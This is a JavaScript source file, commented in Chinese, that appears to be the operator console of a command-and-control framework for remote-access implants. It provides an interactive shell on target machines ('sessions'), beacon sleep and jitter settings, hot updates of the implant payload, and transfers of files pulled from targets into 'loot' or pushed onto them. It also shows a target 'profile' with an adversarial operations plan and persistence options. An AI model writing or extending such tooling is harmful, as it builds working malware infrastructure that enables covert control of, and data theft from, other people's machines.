// 运维面板：热更新、PTY 终端、分块传输、画像、热配置。
const OPS = { pty: null, updateTimer: null, xferTimer: null, cfgFor: "", updRunning: false };
const b64utf8 = s => btoa(unescape(encodeURIComponent(s)));
const unb64 = s => { try { return new TextDecoder("utf-8").decode(Uint8Array.from(atob(s), c => c.charCodeAt(0))); } catch (e) { return ""; } };
function opsLog(id, s) { const e = $(id); if (e) { e.textContent += s; e.scrollTop = e.scrollHeight; } }
function opsStatus(id, s) { const e = $(id); if (e) e.textContent = s || ""; }
function opsKV(id, s) { const e = $(id); if (e) e.innerHTML = s || ""; }

function capReason(s, cap, needStream) {
  if (!s) return "先选择会话";
  if (needStream && !sessCanStream(s)) return "仅 TCP/relay 会话支持";
  if (!sessHasCap(cap, s)) return "该载荷缺少 " + cap + " 能力，请重新生成新版载荷";
  return "";
}

function opsSetTarget() {
  const t = $("ops-target");
  if (!t) return;
  const s = curSession();
  t.textContent = s
    ? ("当前目标：" + (s.username || "-") + "@" + (s.hostname || s.id) + "  [" + s.id + "]")
    : "当前目标：未选择会话";
}

function syncCapButtons() {
  const s = curSession();
  const set = (id, why) => {
    const b = $(id);
    if (!b) return;
    b.disabled = !!why;
    b.title = why || "";
  };
  set("pty-open", capReason(s, "pty", true));
  set("dk-start", capReason(s, "desktop", true));
  const xWhy = capReason(s, "xfer", true);
  set("xfer-get-btn", xWhy);
  set("xfer-put-btn", xWhy);
  const cWhy = capReason(s, "hotcfg", false) || (OPS.cfgFor === S.cur ? "" : "请先点击「读取当前配置」");
  set("ops-cfg-apply", cWhy);
  const uWhy = capReason(s, "update", false) || (OPS.updRunning ? "更新进行中…" : "");
  set("ops-upd-btn", uWhy);
}

function opsSessionChanged(id) {
  if (OPS.pty) { ptyClose(); opsLog("pty-out", "\n[会话已切换，旧 PTY 已关闭]\n"); }
  OPS.cfgFor = "";
  OPS.updRunning = false;
  clearInterval(OPS.updateTimer);
  clearInterval(OPS.xferTimer);
  ["ops-cfg-st", "ops-profile-out", "ops-upd-st", "ops-upd-kv", "ops-profile-kv"]
    .forEach(x => opsStatus(x, ""));
  const po = $("pty-out");
  if (po) po.textContent = "";
  opsSetTarget();
  syncCapButtons();
  if (S.tab === "ops" && id) opsLoadCfg();
}

async function ptyOpen() {
  if (!S.cur) return toast("先选择会话", true);
  const s = curSession();
  const why = capReason(s, "pty", true);
  if (why) return toast(why, true);
  if (OPS.pty) await ptyClose();
  try {
    const j = await api("/api/term/open", {method:"POST", body:{session:S.cur, shell:$("pty-shell").value, cols:100, rows:30}});
    OPS.pty = j.stream || j.stream_id || j.id;
    opsKV("pty-badge", "已连接 <b>" + esc(OPS.pty) + "</b> · " +
      esc((s.username || "-") + "@" + (s.hostname || s.id)) + " [" + esc(S.cur) + "]");
    opsLog("pty-out", "\n[PTY] opened " + OPS.pty + "\n");
  } catch (e) { toast("PTY 打开失败: " + e.message, true); }
}
async function ptyClose() {
  if (!OPS.pty) return;
  const sid = OPS.pty;
  OPS.pty = null; opsKV("pty-badge", "未连接");
  try { await api("/api/term/close", {method:"POST", body:{stream:sid}}); } catch (e) {}
}
async function ptySend() {
  if (!OPS.pty) return toast("先打开 PTY", true);
  const i = $("pty-input"), s = i.value + "\r"; i.value = "";
  try { await api("/api/term/input", {method:"POST", body:{stream:OPS.pty, data_b64:b64utf8(s)}}); }
  catch (e) { toast("PTY 输入失败: " + e.message, true); }
}

async function opsLoadCfg() {
  if (!S.cur) return toast("先选择会话", true);
  const sid = S.cur;
  try {
    const j = await api("/api/sessions/" + sid + "/config");
    if (sid !== S.cur) return;
    OPS.cfgFor = sid;
    syncCapButtons();
    $("ops-sleep").value = j.sleep; $("ops-jitter").value = j.jitter;
    opsStatus("ops-cfg-st", "已读取会话 " + sid + "\n" + JSON.stringify(j.runtime_config || j, null, 2));
  } catch (e) { toast("读取配置失败: " + e.message, true); }
}
async function opsApplyCfg() {
  if (!S.cur) return;
  const why = capReason(curSession(), "hotcfg", false);
  if (why) return toast(why, true);
  if (OPS.cfgFor !== S.cur) return toast("请先点击「读取当前配置」，确认目标后应用", true);
  const patch = {sleep:Number($("ops-sleep").value), jitter:Number($("ops-jitter").value)};
  try {
    const j = await api("/api/sessions/" + S.cur + "/config", {method:"PATCH", body:{patch}});
    opsStatus("ops-cfg-st", "已下发 seq=" + (j.seq || "?") + "，等待载荷 config_ack…\n" + JSON.stringify(j, null, 2));
  } catch (e) { toast("应用配置失败: " + e.message, true); }
}
async function opsProfile() {
  if (!S.cur) return toast("先选择会话", true);
  const sid = S.cur;
  const box = $("ops-profile-out");
  opsStatus("ops-profile-kv", "读取中…");
  try {
    const j = await api("/api/sessions/" + sid + "/profile");
    if (sid !== S.cur) return;
    const env = j.env || {}, advice = j.advice || {}, tags = j.tags || [];
    const risk = advice.risk || "unknown";
    const pname = {windows: "Windows", linux: "Linux", android: "Android"}[advice.platform] || "未知平台";
    const src = j.profile_source === "payload" ? "载荷上报" : "会话元数据";
    const conf = advice.confidence === "low" ? "低" : "高";
    const score = typeof advice.score === "number" ? advice.score : 0;
    const items = (list, cls) => (Array.isArray(list) && list.length)
      ? list.map(it => '<div class="prof-item ' + cls + '">' +
          '<span class="prof-lvl ' + esc(it.level || "info") + '">' + esc(String(it.level || "info").toUpperCase()) + '</span>' +
          '<div><b>' + esc(it.title || "") + '</b>' + esc(it.detail || "") + '</div></div>').join("")
      : '<div class="hint">暂无</div>';
    const chips = (arr, empty) => (Array.isArray(arr) && arr.length)
      ? arr.map(x => '<span class="prof-tag">' + esc(x) + '</span>').join("")
      : '<span class="hint">' + esc(empty) + '</span>';
    opsKV("ops-profile-kv", "<span>风险 <b>" + esc(advice.risk_label || risk) + "</b></span>" +
      "<span>评分 <b>" + esc(score) + "</b>/100</span>");
    box.innerHTML =
      '<div class="prof-head"><span class="ops-risk ' + esc(risk) + '">' + esc(advice.risk_label || risk) + '</span>' +
      '<div class="prof-summary">' + esc(advice.summary || advice.notes || "暂无摘要") + '</div></div>' +
      '<div class="prof-meta"><span>平台 <b>' + esc(pname) + '</b></span><span>来源 <b>' + esc(src) + '</b></span>' +
      '<span>置信度 <b>' + esc(conf) + '</b></span><span>评分 <b>' + esc(score) + '</b>/100</span>' +
      '<span>载荷 <b>' + esc((env.os || "?") + " " + (env.os_version || "") + " / " + (env.arch || "")) + '</b></span></div>' +
      '<div class="prof-tags">' + tags.map(t => '<span class="prof-tag">' + esc(t) + '</span>').join("") + '</div>' +
      '<div class="prof-cols">' +
      '<div class="prof-panel"><h4>环境信号</h4>' + items(advice.findings, "prof-find") + '</div>' +
      '<div class="prof-panel"><h4>建议动作</h4>' + items(advice.recommendations, "prof-rec") + '</div></div>' +
      '<div class="prof-panel prof-plan" style="margin-top:12px">' +
      '<div><span class="prof-plan-k">对抗计划 ops_plan</span>' + chips(advice.ops_plan, "无（保持轻量）") + '</div>' +
      '<div style="margin-top:10px"><span class="prof-plan-k">持久化 persistence</span>' + chips(advice.persistence, "不落地") + '</div></div>' +
      '<details class="prof-raw"><summary class="hint">原始 JSON 画像</summary>' +
      '<pre>' + esc(JSON.stringify(j, null, 2)) + '</pre></details>';
  } catch (e) { toast("读取画像失败: " + e.message, true); }
}
async function opsUpdate() {
  if (!S.cur) return toast("先选择会话", true);
  const sid = S.cur;
  const why = capReason(curSession(), "update", false);
  if (why) return toast(why, true);
  OPS.updRunning = true;
  syncCapButtons();
  const stages = {sent:"已下发", downloading:"下载中", verifying:"校验中", applying:"应用中",
    restarting:"等待系统确认并重启", done:"已完成", failed:"失败", rejected:"被拒绝",
    verify_failed:"校验失败"};
  const terminal = ["done", "failed", "rejected", "verify_failed"];
  try {
    const j = await api("/api/update", {method:"POST", body:{session:sid}});
    if (sid !== S.cur) return;
    const uid = j.update_id;
    opsKV("ops-upd-kv", "更新包 <b>" + esc(j.payload_name || "-") + "</b> · update_id <b>" + esc(uid) + "</b>");
    opsStatus("ops-upd-st", "已下发更新 " + (j.payload_name || "") + "，等待载荷回报…");
    clearInterval(OPS.updateTimer);
    OPS.updateTimer = setInterval(async () => {
      try {
        const u = await api("/api/update/" + uid);
        if (sid !== S.cur) return;
        const st = String(u.stage || u.status || "");
        let txt = "状态：" + (stages[st] || st) + "（" + String(u.status || "") + "）";
        if (u.error) txt += "\n错误：" + u.error;
        opsStatus("ops-upd-st", txt);
        if (terminal.includes(String(u.status || "")) || terminal.includes(st)) {
          clearInterval(OPS.updateTimer);
          OPS.updRunning = false;
          syncCapButtons();
        }
      } catch (e) {
        clearInterval(OPS.updateTimer);
        OPS.updRunning = false;
        syncCapButtons();
      }
    }, 1000);
  } catch (e) {
    OPS.updRunning = false;
    syncCapButtons();
    opsStatus("ops-upd-st", "失败：" + e.message);
    toast("热更新失败: " + e.message, true);
  }
}

async function xferLoadLoot() {
  const dl = $("xfer-loot-list"); if (!dl) return;
  try {
    const j = await api("/api/loot");
    dl.innerHTML = "";
    (j.loot || []).filter(it => !it.dir).slice(0, 200).forEach(it => {
      const o = document.createElement("option"); o.value = it.name; dl.appendChild(o);
    });
  } catch (e) {}
}
function opsXferPoll(id, prefix, isPut) {
  clearInterval(OPS.xferTimer);
  const btn = $(isPut ? "xfer-put-btn" : "xfer-get-btn");
  if (btn) btn.disabled = true;
  const render = async () => {
    try {
      const x = await api("/api/xfer/" + id);
      const pct = x.size > 0 ? Math.min(100, Math.round(100 * x.offset / x.size)) : (x.state === "done" ? 100 : 0);
      $(prefix + "-bar").style.width = pct + "%";
      opsKV(prefix + "-kv", "xfer <b>" + esc(x.xfer_id) + "</b> · " + esc(x.state) + " · " + pct + "%");
      let s = "state:  " + x.state + "\nprogress: " + x.offset + " / " + x.size + " bytes (" + pct + "%)\n" +
              "wire:   " + (x.wire_bytes || 0) + "  raw: " + (x.raw_bytes || 0) + "\nencoding: " + x.enc + " · chunk " + x.chunk_size;
      if (x.saved_path) s += "\nsaved:  " + x.saved_path;
      if (x.error) s += "\nerror:  " + x.error;
      opsStatus(prefix + "-st", s);
      if (["done", "failed", "cancelled"].includes(x.state)) {
        clearInterval(OPS.xferTimer); if (btn) btn.disabled = false;
        if (x.state === "done" && !isPut) xferLoadLoot();
      }
    } catch (e) { clearInterval(OPS.xferTimer); if (btn) btn.disabled = false; }
  };
  render();
  OPS.xferTimer = setInterval(render, 500);
}
async function xferGet() {
  if (!S.cur) return toast("先选择会话", true);
  const why = capReason(curSession(), "xfer", true);
  if (why) return toast(why, true);
  const path = $("xfer-get-path").value.trim(); if (!path) return toast("填写目标机路径", true);
  try {
    const body = {session:S.cur, path, enc:$("xfer-get-enc").value};
    if ($("xfer-get-name").value.trim()) body.name = $("xfer-get-name").value.trim();
    const j = await api("/api/xfer/get", {method:"POST", body});
    opsXferPoll(j.xfer_id, "xfer-get", false);
  } catch (e) { toast("下载失败: " + e.message, true); }
}
async function xferPut() {
  if (!S.cur) return toast("先选择会话", true);
  const why = capReason(curSession(), "xfer", true);
  if (why) return toast(why, true);
  const local = $("xfer-put-local").value.trim(), remote = $("xfer-put-remote").value.trim();
  if (!local || !remote) return toast("填写 loot 文件名和目标路径", true);
  try {
    const j = await api("/api/xfer/put", {method:"POST", body:{session:S.cur,
      local_path:local, remote_path:remote, enc:$("xfer-put-enc").value,
      rate_kbps:Number($("xfer-put-rate").value || 0)}});
    opsXferPoll(j.xfer_id, "xfer-put", true);
  } catch (e) { toast("上传失败: " + e.message, true); }
}

function opsTabChange(name) {
  if (name === "xfer") xferLoadLoot();
  else if (name === "ops" && S.cur) opsLoadCfg();
  if (name !== "pty" && OPS.pty) ptyClose();
  opsSetTarget();
  syncCapButtons();
}
function opsOnEvent(k, d) {
  if (!OPS.pty || d.stream !== OPS.pty) return;
  if (k === "term_data" && d.data) opsLog("pty-out", unb64(d.data));
  else if (k === "term_exit") { opsLog("pty-out", "\n[exit " + d.code + "]\n"); OPS.pty = null; opsKV("pty-badge", "已退出"); }
  else if (k === "term_error") opsLog("pty-out", "\n[error] " + (d.error || "") + "\n");
}
document.addEventListener("DOMContentLoaded", () => {
  if (!$("p-ops")) return;
  $("pty-open").onclick = ptyOpen; $("pty-close").onclick = ptyClose;
  $("pty-send").onclick = ptySend;
  $("pty-input").onkeydown = e => { if (e.key === "Enter") { e.preventDefault(); ptySend(); } };
  $("ops-cfg-load").onclick = opsLoadCfg; $("ops-cfg-apply").onclick = opsApplyCfg;
  $("ops-profile-btn").onclick = opsProfile; $("ops-upd-btn").onclick = opsUpdate;
  $("xfer-get-btn").onclick = xferGet; $("xfer-put-btn").onclick = xferPut;
  opsSetTarget();
  syncCapButtons();
});
